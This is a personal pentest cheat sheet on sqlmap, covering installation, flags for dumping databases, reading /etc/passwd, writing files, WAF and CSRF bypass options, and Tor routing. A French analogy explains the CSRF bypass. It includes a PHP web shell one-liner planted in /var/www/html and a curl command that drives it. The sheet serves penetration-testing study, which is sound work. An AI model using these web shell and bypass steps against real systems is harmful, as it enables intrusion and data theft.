
![[Pasted image 20260522160025.png]]

---
## Databases supported
![[Pasted image 20260519221152.png]]

---
## Install
```shell
sudo apt install sqlmap
```
or
```shell
git clone --depth 1 https://github.com/sqlmapproject/sqlmap.git sqlmap-dev
```
## Run
```shell
python sqlmap.py
```
## Help
```shell
sqlmap -hh
```

---
## Basic usage

| description                          | flags                       | Possibilities                       |
| ------------------------------------ | --------------------------- | ----------------------------------- |
| URL                                  | -u                          |                                     |
| Header                               | -H                          | header=value                        |
| Cookie                               | --cookie=                   |                                     |
| Specify a database                   | --dbms=""                   | mysql                               |
| Method                               | --method                    | POST, PATCH, PUT, ...               |
|                                      |                             |                                     |
| Proxy                                | --proxy=""                  | socks4://177.39.187.70:33283        |
| Use multiple proxy in a file         | --proxy-file                |                                     |
|                                      |                             |                                     |
| Skip User Validation                 | --batch                     |                                     |
| Extract data if injection found      | --dump                      |                                     |
| Extract data for all injection found | --dump-all                  |                                     |
| Exclude unwanted system database     | --dump-all --exclude-sysdbs | (their are useless for pen-testers) |
|                                      |                             |                                     |
## OS Execution
| description                              | flags          | Possibilities                                             |
| ---------------------------------------- | -------------- | --------------------------------------------------------- |
| Check for database admin (dba) privilege | --is-dba       | `LOAD DATA LOCAL INFILE '/etc/passwd' INTO TABLE passwd;` |
| read a mentionned file if dba            | --file-read "" | "/etc/passwd"                                             |
|                                          |                |                                                           |
| Specify the file content from to write   | --file-write   | "shell.php"                                               |
| Specify where to write content           | --file-dest    | "/var/www/html/shell.php"                                 |
|                                          |                |                                                           |
| SQLmap autonomous web shell              | --os-shell     |                                                           |
Reminder for the webshell if you have dba and write permissions on the db.
1. Make the webshell
```shell
echo '<?php system($_GET["cmd"]); ?>' > shell.php
```
2.  Throw command to it
```shell
curl http://www.example.com/shell.php?cmd=ls+-la
```

## Filtering output

| description | flags      | Possibilities   |
| ----------- | ---------- | --------------- |
|             | -T         | users           |
|             | -D         | testdb          |
|             | -C         | name,surname    |
|             | --where="" | name LIKE 'f%'  |
|             | --search   | -T user -C pass |
|             |            |                 |

## Bypass Mechanisms

| description                                                                                                                         | flags          | Possibilities                                                                                                                                                             |
| ----------------------------------------------------------------------------------------------------------------------------------- | -------------- | ------------------------------------------------------------------------------------------------------------------------------------------------------------------------- |
| Randomise user agent                                                                                                                | --random-agent | or --mobile to emulate a phone                                                                                                                                            |
| Automate csrf token recuperation                                                                                                    | --csrf-token   | keyparameter of csrf token (ex : t0ken)                                                                                                                                   |
| randomize a parameter                                                                                                               | --randomize=   | parameter key to be randomised (ex: randomize=id)                                                                                                                         |
|                                                                                                                                     |                |                                                                                                                                                                           |
| Tamper are Python scripts for modifying requests just before being sent to the target, in most cases to bypass some WAF protection. | --tamper=      | 0eunion, base64encode, between, commalesslimit                                                                                                                            |
| List all tampers for sqlmap                                                                                                         | --list-tampers |                                                                                                                                                                           |
|                                                                                                                                     |                |                                                                                                                                                                           |
| bypass mechanisms WAF by chunking data                                                                                              | --chunked      | (splits the POST request's body into so-called "chunks." Blacklisted SQL keywords are split between chunks in a way that the request containing them can pass unnoticed.) |
|                                                                                                                                     |                |                                                                                                                                                                           |

### Encode parameters with python

| Execute python code | --eval="" | python code |
| ------------------- | --------- | ----------- |
```shell
sqlmap -u "http://www.example.com/?id=1&h=c4ca4238a0b923820dcc509a6f75849b" --eval="import hashlib; h=hashlib.md5(id).hexdigest()"
```

## Tor connection
| description                                                                                   | flags       | Possibilities |
| --------------------------------------------------------------------------------------------- | ----------- | ------------- |
| automatically try to find the local (tor) port and use it appropriately.                      | --tor       |               |
| connect to the `https://check.torproject.org/` and check the response for the intended result | --check-tor |               |

---
## Knowledge


### Sqlmap CSRF bypass mechanism 
```
le token CSRF est comme un badge visiteur à l'accueil d'un bâtiment. Il empêche les gens qui sont dans la rue de donner des ordres à l'intérieur (le CSRF). SQLMap, c'est quelqu'un qui rentre par la porte principale, prend un badge visiteur valide, et s'en sert pour aller saboter les archives à l'intérieur (l'injection SQL). Le système de badge fonctionne très bien, mais il n'a pas été conçu pour empêcher le sabotage !
```

#### WAF Detection
```
In case of a positive detection, to identify the actual protection mechanism, SQLMap uses a third-party library [identYwaf](https://github.com/stamparm/identYwaf), containing the signatures of 80 different WAF solutions. If we wanted to skip this heuristical test altogether (i.e., to produce less noise), we can use switch `--skip-waf`.
```

---
## Ressources

- [wiki](https://github.com/sqlmapproject/sqlmap/wiki/Usage)
